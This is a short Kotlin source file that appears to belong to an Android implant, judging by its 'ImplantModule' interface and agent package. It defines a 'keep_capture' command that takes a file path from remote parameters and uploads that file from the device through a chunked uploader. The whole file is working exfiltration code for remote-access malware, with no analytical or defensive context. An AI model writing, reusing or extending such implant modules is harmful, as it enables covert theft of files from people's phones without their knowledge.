package com.platform.agent.modules

import android.content.Context
import com.platform.agent.net.ChunkedUploader
import org.json.JSONObject
import java.io.File

object KeepCaptureModule : ImplantModule {
    override val commandName: String = "keep_capture"

    override fun execute(context: Context, params: JSONObject): JSONObject {
        val outputPath = params.optString("output_path", "").trim()
        if (outputPath.isEmpty()) {
            return JSONObject()
                .put("ok", false)
                .put("error", "missing_output_path")
        }

        val file = File(outputPath)
        val mimeType = params.optString("mime_type", "")
            .trim()
            .ifEmpty { "application/octet-stream" }

        return ChunkedUploader.uploadFile(context, file, mimeType)
    }
}
